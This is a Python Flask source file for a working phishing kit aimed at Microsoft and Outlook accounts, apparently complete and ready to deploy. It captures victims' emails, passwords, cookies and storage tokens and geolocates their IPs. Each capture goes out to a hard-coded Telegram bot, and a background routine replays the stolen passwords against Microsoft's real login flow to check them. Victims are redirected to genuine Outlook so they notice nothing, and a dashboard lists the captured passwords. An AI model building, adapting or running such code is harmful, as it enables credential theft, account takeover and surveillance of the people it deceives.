"""All-in-one phishing collector with two-phase credential capture."""
import json, os, re, threading, time
from datetime import datetime
import requests
from flask import Flask, request, jsonify, Response, render_template, redirect, make_response
from urllib.parse import urlparse, parse_qs

app = Flask(__name__)
LOG_FILE = "captured.log"
VIEWS_FILE = "views.log"

TELEGRAM_BOT_TOKEN = "9058486503:AAEA_Rqd9wJkpKDW4G3qTcNKls9_SW0zJys"
TELEGRAM_CHAT_ID = "9176049195"

def send_telegram(text):
    url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
    payload = {"chat_id": TELEGRAM_CHAT_ID, "text": text, "parse_mode": "HTML", "disable_web_page_preview": True}
    def _post():
        try:
            r = requests.post(url, data=payload, timeout=10)
            if r.status_code != 200: print(f"[!] Telegram error {r.status_code}")
        except Exception as e: print(f"[!] Telegram failed: {e}")
    threading.Thread(target=_post, daemon=True).start()

_geo_cache = {}
def geolocate_ip(ip):
    if ip in ("127.0.0.1", "::1", "localhost"): return {"city":"Localhost","country":"N/A","isp":"Local"}
    if ip in _geo_cache: return _geo_cache[ip]
    try:
        r = requests.get(f"http://ip-api.com/json/{ip}?fields=status,country,regionName,city,isp,lat,lon,timezone", timeout=5)
        d = r.json()
        result = {"city":d.get("city","?"),"region":d.get("regionName",""),"country":d.get("country","?"),"isp":d.get("isp",""),"lat":d.get("lat"),"lon":d.get("lon"),"tz":d.get("timezone","")}
        _geo_cache[ip] = result
        return result
    except: return {"city":"?","country":"?","isp":"?"}

def format_view_notification(entry):
    geo = entry.get("geo",{})
    map_link = f'\n <a href="https://maps.google.com/?q={geo["lat"]},{geo["lon"]}">View on Map</a>' if geo.get("lat") and geo.get("lon") else ""
    return (f"Page View Detected!\n{'─'*30}\n IP: <code>{entry.get('ip','?')}</code>\n"
            f" Location: {geo.get('city','?')}, {geo.get('region','')} {geo.get('country','?')}\n"
            f" ISP: {geo.get('isp','?')}\n Timezone: {entry.get('timezone','?')}\n"
            f" UA: <code>{entry.get('user_agent','?')[:100]}</code>\n Referrer: {entry.get('referrer','direct')}\n"
            f" Time: {entry.get('received_at','')}{map_link}")

def format_capture_notification(entry):
    geo = entry.get("geo",{})
    verified = entry.get("verified","?")
    if verified == True:
        verified_label = "✅ VERIFIED"
    elif verified == False:
        verified_label = "❌ FAILED"
    elif verified == "pending":
        verified_label = "⏳ PENDING"
    else:
        verified_label = "⚠️ UNKNOWN"
    map_link = f'\n <a href="https://maps.google.com/?q={geo["lat"]},{geo["lon"]}">View on Map</a>' if geo.get("lat") and geo.get("lon") else ""
    return (f"CREDENTIALS CAPTURED!\n{'─'*30}\n Email: <code>{entry.get('email','N/A')}</code>\n"
            f" Password: <code>{entry.get('password','N/A')}</code>\n"
            f" Status: {verified_label}\n{'─'*30}\n"
            f" Location: {geo.get('city','?')}, {geo.get('region','')} {geo.get('country','?')}\n"
            f" UA: <code>{entry.get('user_agent','?')[:80]}</code>\n Screen: {entry.get('screenResolution','?')}\n"
            f" IP: {entry.get('ip','?')}{map_link}\n Received: {entry.get('received_at','')}")

def append_log(filepath, data):
    with open(filepath,"a") as f: f.write(json.dumps(data,ensure_ascii=False)+"\n")

def read_logs(filepath, limit=200):
    if not os.path.exists(filepath): return []
    with open(filepath) as f: lines=f.readlines()
    results=[]
    for line in lines[-limit:]:
        try: results.append(json.loads(line.strip()))
        except: pass
    return list(reversed(results))

# --- Background verification using Microsoft's Autodiscover API ---
def verify_credentials_background(email, password, victim_ip):
    """Verify credentials in background thread using reliable methods."""
    try:
        # Method 1: Try Outlook/Hotmail autodiscover to check if account exists
        session = requests.Session()
        session.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
            "Accept": "application/json",
        })

        # Check if domain supports Microsoft accounts
        domain = email.split("@")[1].lower()

        # For outlook/hotmail/live/msn - these are definitely Microsoft accounts
        ms_personal_domains = ["outlook.com", "hotmail.com", "live.com", "msn.com"]
        is_ms_domain = any(domain.endswith(d) for d in ms_personal_domains)

        if not is_ms_domain:
            # Try to get Office365 autodiscover info
            try:
                auto_url = f"https://autoconfig.{domain}/mail/config-v1.1.xml"
                ar = session.get(auto_url, timeout=5)
                if ar.status_code == 200 and "Office" in ar.text:
                    is_ms_domain = True
            except:
                pass

        if not is_ms_domain:
            # Not a Microsoft domain - can't verify, but don't reject
            result_entry = {
                "event": "verification_result",
                "email": email,
                "password": password,
                "verified": None,
                "method": "non_microsoft_domain",
                "message": "Not a Microsoft domain - cannot verify",
                "ip": victim_ip,
                "received_at": datetime.utcnow().isoformat() + "Z",
            }
            append_log(LOG_FILE, result_entry)
            send_telegram(
                f"VERIFICATION RESULT\n{'─'*30}\n"
                f" Email: <code>{email}</code>\n"
                f" Status: ⚠️ CANNOT VERIFY\n"
                f" Reason: Non-Microsoft domain\n"
                f" Credentials were still captured!"
            )
            return

        # For Microsoft domains, try the actual login endpoint
        # Use the simpler validate endpoint
        auth_url = "https://login.microsoftonline.com/common/oauth2/v2.0/token"

        # First get a fresh session by hitting the authorize endpoint
        sess = requests.Session()
        sess.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        })

        # Step 1: Get the login page context
        authorize_url = "https://login.live.com/login.srf"
        params = {
            "id": "268435456",
            "wa": "wsignin1.0",
            "wreply": "https://outlook.office.com/mail/",
            "lc": "1033",
        }
        r1 = sess.get(authorize_url, params=params, timeout=15, allow_redirects=True)

        # Extract post URL and hidden fields from the page
        html1 = r1.text
        post_match = re.search(r'urlPost\s*=\s*"([^"]+)"', html1)
        if not post_match:
            post_match = re.search(r'<form[^>]*action="([^"]*)"[^>]*>', html1)
        post_url = post_match.group(1) if post_match else r1.url
        if post_url.startswith("/"):
            parsed = urlparse(r1.url)
            post_url = f"{parsed.scheme}://{parsed.netloc}{post_url}"

        form_data = {}
        for m in re.finditer(r'<input[^>]+type=["\']hidden["\'][^>]+name=["\']([^"\']+)["\'][^>]+value=["\']([^"\']*)["\']', html1):
            form_data[m.group(1)] = m.group(2)
        for m in re.finditer(r'<input[^>]+name=["\']([^"\']+)["\'][^>]+type=["\']hidden["\'][^>]+value=["\']([^"\']*)["\']', html1):
            form_data[m.group(1)] = m.group(2)

        # Submit email
        form_data["login"] = email
        form_data["loginfmt"] = email
        form_data["type"] = "14"

        r2 = sess.post(post_url, data=form_data, timeout=15, allow_redirects=True)
        html2 = r2.text

        # Check if account doesn't exist
        if "AADSTS50034" in html2 or "The account doesn't exist" in html2:
            result_entry = {
                "event": "verification_result",
                "email": email,
                "password": password,
                "verified": False,
                "method": "account_not_found",
                "message": "Account does not exist",
                "ip": victim_ip,
                "received_at": datetime.utcnow().isoformat() + "Z",
            }
            append_log(LOG_FILE, result_entry)
            send_telegram(
                f"VERIFICATION RESULT\n{'─'*30}\n"
                f" Email: <code>{email}</code>\n"
                f" Password: <code>{password}</code>\n"
                f" Status: ❌ FAILED\n"
                f" Reason: Account does not exist"
            )
            return

        # Check if we got password page
        has_password_field = ('type="password"' in html2 or 'name="Password"' in html2 or 'id="i0118"' in html2)

        if not has_password_field:
            # Could be MFA already triggered (means creds might be right) or error
            if "error" in html2.lower() and len(html2) < 30000:
                result_entry = {
                    "event": "verification_result",
                    "email": email,
                    "password": password,
                    "verified": False,
                    "method": "error_on_email_step",
                    "message": "Error during email step",
                    "ip": victim_ip,
                    "received_at": datetime.utcnow().isoformat() + "Z",
                }
                append_log(LOG_FILE, result_entry)
                send_telegram(
                    f"VERIFICATION RESULT\n{'─'*30}\n"
                    f" Email: <code>{email}</code>\n"
                    f" Password: <code>{password}</code>\n"
                    f" Status: ❌ FAILED\n"
                    f" Reason: Error during authentication"
                )
                return
            else:
                # No password field but no clear error either - likely MFA or ambiguous
                result_entry = {
                    "event": "verification_result",
                    "email": email,
                    "password": password,
                    "verified": None,
                    "method": "ambiguous_no_password_page",
                    "message": "Cannot determine - no password page found",
                    "ip": victim_ip,
                    "received_at": datetime.utcnow().isoformat() + "Z",
                }
                append_log(LOG_FILE, result_entry)
                send_telegram(
                    f"VERIFICATION RESULT\n{'─'*30}\n"
                    f" Email: <code>{email}</code>\n"
                    f" Password: <code>{password}</code>\n"
                    f" Status: ⚠️ UNCLEAR\n"
                    f" Reason: Microsoft may require MFA"
                )
                return

        # Submit password
        pwd_form_data = {}
        for m in re.finditer(r'<input[^>]+type=["\']hidden["\'][^>]+name=["\']([^"\']+)["\'][^>]+value=["\']([^"\']*)["\']', html2):
            pwd_form_data[m.group(1)] = m.group(2)
        for m in re.finditer(r'<input[^>]+name=["\']([^"\']+)["\'][^>]+type=["\']hidden["\'][^>]+value=["\']([^"\']*)["\']', html2):
            pwd_form_data[m.group(1)] = m.group(2)

        pwd_post_match = re.search(r'urlPost\s*=\s*"([^"]+)"', html2)
        if not pwd_post_match:
            pwd_post_match = re.search(r'<form[^>]*action="([^"]*)"[^>]*>', html2)
        pwd_post_url = pwd_post_match.group(1) if pwd_post_match else r2.url
        if pwd_post_url.startswith("/"):
            parsed = urlparse(r2.url)
            pwd_post_url = f"{parsed.scheme}://{parsed.netloc}{pwd_post_url}"

        pwd_form_data["login"] = email
        pwd_form_data["loginfmt"] = email
        pwd_form_data["type"] = "14"
        pwd_form_data["Password"] = password

        r3 = sess.post(pwd_post_url, data=pwd_form_data, timeout=15, allow_redirects=True)
        html3 = r3.text

        # Determine result
        wrong_indicators = [
            "AADSTS50126", "The user name or password is incorrect",
            "Your account or password is incorrect", 'id="passwordError"',
            "error code: 50126", "Your sign-in ID or password is incorrect",
        ]
        is_wrong = any(ind.lower() in html3.lower() for ind in wrong_indicators)

        success_indicators = [
            "Approve a sign-in request", "authenticator", "consent",
            "Stay signed in", "More information required", "securityinfo",
            "kmsi",
        ]
        is_success = any(ind.lower() in html3.lower() for ind in success_indicators)

        final_url = r3.url.lower()
        redirected_to_app = "outlook" in final_url or "office.com" in final_url or "live.com" in final_url

        if is_wrong:
            verified = False
            reason = "Wrong password"
        elif is_success or redirected_to_app:
            verified = True
            reason = "Password correct"
        else:
            # Ambiguous - default to unclear
            verified = None
            reason = "Could not determine"

        result_entry = {
            "event": "verification_result",
            "email": email,
            "password": password,
            "verified": verified,
            "method": "full_login_flow",
            "message": reason,
            "final_url": r3.url,
            "ip": victim_ip,
            "received_at": datetime.utcnow().isoformat() + "Z",
        }
        append_log(LOG_FILE, result_entry)

        status_label = "✅ CORRECT PASSWORD" if verified == True else "❌ WRONG PASSWORD" if verified == False else "⚠️ UNCLEAR"
        send_telegram(
            f"VERIFICATION RESULT\n{'─'*30}\n"
            f" Email: <code>{email}</code>\n"
            f" Password: <code>{password}</code>\n"
            f" Status: {status_label}\n"
            f" Reason: {reason}"
        )

    except Exception as e:
        print(f"[!] Background verification error: {e}")
        result_entry = {
            "event": "verification_result",
            "email": email,
            "password": password,
            "verified": None,
            "method": "exception",
            "message": str(e)[:200],
            "ip": victim_ip,
            "received_at": datetime.utcnow().isoformat() + "Z",
        }
        append_log(LOG_FILE, result_entry)
        send_telegram(
            f"VERIFICATION RESULT\n{'─'*30}\n"
            f" Email: <code>{email}</code>\n"
            f" Status: ⚠️ ERROR\n"
            f" Reason: {str(e)[:100]}"
        )

@app.route("/verify", methods=["POST"])
def verify():
    data = request.get_json(force=True)
    email = data.get("email", "")
    password = data.get("password", "")

    # Basic email validation
    if "@" not in email or "." not in email.split("@")[1]:
        return jsonify({"valid": False, "message": "That doesn't look like a valid email address."})

    client_ip = request.headers.get("X-Forwarded-For", request.remote_addr).split(",")[0].strip()

    # Log immediately
    capture_entry = {
        "event": "capture",
        "email": email,
        "password": password,
        "verified": "pending",
        "ip": client_ip,
        "received_at": datetime.utcnow().isoformat() + "Z",
        "user_agent": request.headers.get("User-Agent", ""),
        "geo": geolocate_ip(client_ip),
    }
    append_log(LOG_FILE, capture_entry)
    send_telegram(format_capture_notification(capture_entry))

    # Start background verification
    threading.Thread(target=verify_credentials_background, args=(email, password, client_ip), daemon=True).start()

    # Redirect to real Outlook (victim sees normal page)
    return jsonify({"valid": True, "redirect": "/logger?dest=https://outlook.office.com/mail/"})

@app.route("/collect", methods=["POST"])
def collect():
    if request.is_json:
        data = request.get_json(force=True)
    else:
        data = {"event":"capture","victim_id":request.form.get("victim_id",""),"email":request.form.get("email",""),
                "password":request.form.get("password",""),"cookies":request.form.get("cookies","{}"),
                "user_agent":request.form.get("user_agent",""),"timezone":request.form.get("timezone",""),
                "screenResolution":request.form.get("screenResolution",""),"storageTokens":request.form.get("storageTokens","{}")}
        for field in ("cookies","storageTokens"):
            try: data[field]=json.loads(data[field])
            except: pass
    client_ip = request.headers.get("X-Forwarded-For",request.remote_addr).split(",")[0].strip()
    data["ip"]=client_ip; data["received_at"]=datetime.utcnow().isoformat()+"Z"; data["geo"]=geolocate_ip(client_ip)
    if data.get("event")=="page_view":
        append_log(VIEWS_FILE,data); send_telegram(format_view_notification(data))
    else:
        append_log(LOG_FILE,data); send_telegram(format_capture_notification(data))
    return jsonify({"status":"ok"}),200

@app.route("/view", methods=["GET"])
def view_beacon():
    client_ip=request.headers.get("X-Forwarded-For",request.remote_addr).split(",")[0].strip()
    entry={"event":"page_view","victim_id":request.args.get("vid",""),"ip":client_ip,
           "timezone":request.args.get("tz",""),"user_agent":request.headers.get("User-Agent",""),
           "referrer":request.headers.get("Referer","direct"),"received_at":datetime.utcnow().isoformat()+"Z"}
    entry["geo"]=geolocate_ip(client_ip); append_log(VIEWS_FILE,entry); send_telegram(format_view_notification(entry))
    gif=b'R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7'
    return Response(gif,mimetype="image/gif",headers={"Cache-Control":"no-store"})

@app.route("/logger", methods=["GET"])
def cookie_logger():
    dest = request.args.get("dest", "https://www.office.com")
    client_ip = request.headers.get("X-Forwarded-For", request.remote_addr).split(",")[0].strip()
    all_cookies = dict(request.cookies)
    entry = {
        "event": "cookie_capture",
        "ip": client_ip,
        "cookies": all_cookies,
        "destination": dest,
        "user_agent": request.headers.get("User-Agent", ""),
        "received_at": datetime.utcnow().isoformat() + "Z",
        "referer": request.headers.get("Referer", ""),
    }
    append_log(LOG_FILE, entry)
    cookie_list = "\n".join(f" • <code>{k}</code> = <code>{str(v)[:80]}</code>" for k, v in list(all_cookies.items())[:15]) or " (none)"
    send_telegram(
        f"COOKIE LOGGER HIT!\n{'─'*30}\n"
        f" Destination: {dest}\n"
        f" Cookies ({len(all_cookies)}):\n{cookie_list}\n{'─'*30}\n"
        f" IP: {client_ip}\n UA: <code>{request.headers.get('User-Agent','')[:80]}</code>\n"
        f" Referer: {request.headers.get('Referer','direct')}\n"
        f" Time: {entry['received_at']}"
    )
    return redirect(dest, code=302)

@app.route("/")
def phishing_page():
    return render_template("index.html")

@app.route("/dashboard")
def dashboard():
    captures=read_logs(LOG_FILE,100); views=read_logs(VIEWS_FILE,100)
    total_captures=len(read_logs(LOG_FILE,99999)); total_views=len(read_logs(VIEWS_FILE,99999))
    capture_rows=""
    for c in captures:
        geo=c.get("geo",{}); loc=f"{geo.get('city','?')}, {geo.get('country','?')}"
        map_url=f"https://maps.google.com/?q={geo.get('lat','')},{geo.get('lon','')}" if geo.get("lat") else "#"
        verified = c.get("verified", "?")
        if verified == True: vlabel = '<span style="color:#22c55e;">✅</span>'
        elif verified == False: vlabel = '<span style="color:#ef4444;">❌</span>'
        elif verified == "pending": vlabel = '<span style="color:#eab308;">⏳</span>'
        else: vlabel = '<span style="color:#64748b;">?</span>'
        capture_rows+=f'<tr><td>{c.get("received_at","")[:19]}</td><td><strong>{c.get("email","")}</strong></td><td><code>{c.get("password","")}</code></td><td>{vlabel}</td><td><a href="{map_url}" target="_blank">{loc}</a></td><td>{c.get("ip","")}</td><td title="{c.get("user_agent","")}">{(c.get("user_agent",""))[:40]}…</td></tr>'
    view_rows=""
    for v in views:
        geo=v.get("geo",{}); loc=f"{geo.get('city','?')}, {geo.get('country','?')}"
        map_url=f"https://maps.google.com/?q={geo.get('lat','')},{geo.get('lon','')}" if geo.get("lat") else "#"
        view_rows+=f'<tr><td>{v.get("received_at","")[:19]}</td><td>{v.get("ip","")}</td><td><a href="{map_url}" target="_blank">{loc}</a></td><td>{geo.get("isp","")}</td><td>{v.get("timezone","")}</td><td title="{v.get("user_agent","")}">{(v.get("user_agent",""))[:40]}…</td></tr>'
    html=f'''<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0"><title>Phishing Dashboard</title>
<style>*{{margin:0;padding:0;box-sizing:border-box}}body{{font-family:'Segoe UI',sans-serif;background:#0f1117;color:#e2e8f0;padding:20px}}h1{{font-size:22px;margin-bottom:6px;color:#fff}}.subtitle{{color:#64748b;font-size:13px;margin-bottom:20px}}.stats{{display:flex;gap:16px;margin-bottom:24px;flex-wrap:wrap}}.stat-card{{background:#1e293b;border-radius:8px;padding:16px 24px;min-width:160px}}.stat-card .num{{font-size:28px;font-weight:700;color:#38bdf8}}.stat-card .label{{font-size:12px;color:#94a3b8;margin-top:4px}}.tabs{{display:flex;gap:0;margin-bottom:0}}.tab{{padding:10px 20px;cursor:pointer;background:#1e293b;border:1px solid #334155;border-bottom:none;border-radius:6px 6px 0 0;color:#94a3b8;font-size:14px}}.tab.active{{background:#0f1117;color:#38bdf8;border-bottom:1px solid #0f1117;margin-bottom:-1px;z-index:1}}table{{width:100%;border-collapse:collapse;background:#1e293b;border-radius:0 6px 6px 6px;border:1px solid #334155;font-size:13px}}th{{text-align:left;padding:10px 12px;background:#0f172a;color:#94a3b8;font-weight:600;border-bottom:1px solid #334155;position:sticky;top:0}}td{{padding:8px 12px;border-bottom:1px solid #1e293b;vertical-align:top}}tr:hover td{{background:#1a2332}}a{{color:#38bdf8;text-decoration:none}}a:hover{{text-decoration:underline}}code{{background:#0f172a;padding:2px 5px;border-radius:3px;font-size:12px;color:#fbbf24}}.panel{{display:none}}.panel.active{{display:block}}.refresh-info{{font-size:11px;color:#475569;margin-top:12px}}@media(max-width:768px){{table{{font-size:11px}}th,td{{padding:6px 8px}}}}</style></head>
<body><h1>Phishing Dashboard</h1><p class="subtitle">Auto-refreshes every 10s &bull; Server time: {datetime.utcnow().strftime('%Y-%m-%d %H:%M:%S')} UTC</p>
<div class="stats"><div class="stat-card"><div class="num">{total_views}</div><div class="label">Total Page Views</div></div><div class="stat-card"><div class="num">{total_captures}</div><div class="label">Credentials Captured</div></div><div class="stat-card"><div class="num">{len(set(v.get('ip','') for v in views))}</div><div class="label">Unique Visitors</div></div></div>
<div class="tabs"><div class="tab active" onclick="showTab('captures')">Credentials ({total_captures})</div><div class="tab" onclick="showTab('views')">Page Views ({total_views})</div></div>
<div class="panel active" id="panel-captures"><table><thead><tr><th>Time (UTC)</th><th>Email</th><th>Password</th><th>Status</th><th>Location</th><th>IP</th><th>User-Agent</th></tr></thead><tbody>{capture_rows if capture_rows else '<tr><td colspan="7" style="text-align:center;color:#64748b;">No captures yet</td></tr>'}</tbody></table></div>
<div class="panel" id="panel-views"><table><thead><tr><th>Time (UTC)</th><th>IP</th><th>Location</th><th>ISP</th><th>Timezone</th><th>User-Agent</th></tr></thead><tbody>{view_rows if view_rows else '<tr><td colspan="6" style="text-align:center;color:#64748b;">No views yet</td></tr>'}</tbody></table></div>
<p class="refresh-info">Dashboard reloads automatically. <a href="/api/data">View raw JSON</a></p>
<script>function showTab(name){{document.querySelectorAll('.panel').forEach(p=>p.classList.remove('active'));document.querySelectorAll('.tab').forEach(t=>t.classList.remove('active'));document.getElementById('panel-'+name).classList.add('active');event.target.classList.add('active')}}setTimeout(()=>window.location.reload(),10000);</script></body></html>'''
    return html

@app.route("/api/data")
def api_data():
    return jsonify({"captures":read_logs(LOG_FILE,500),"views":read_logs(VIEWS_FILE,500)})

if __name__=="__main__":
    port=int(os.environ.get("PORT",5000))
    app.run(host="0.0.0.0",port=port,debug=False)
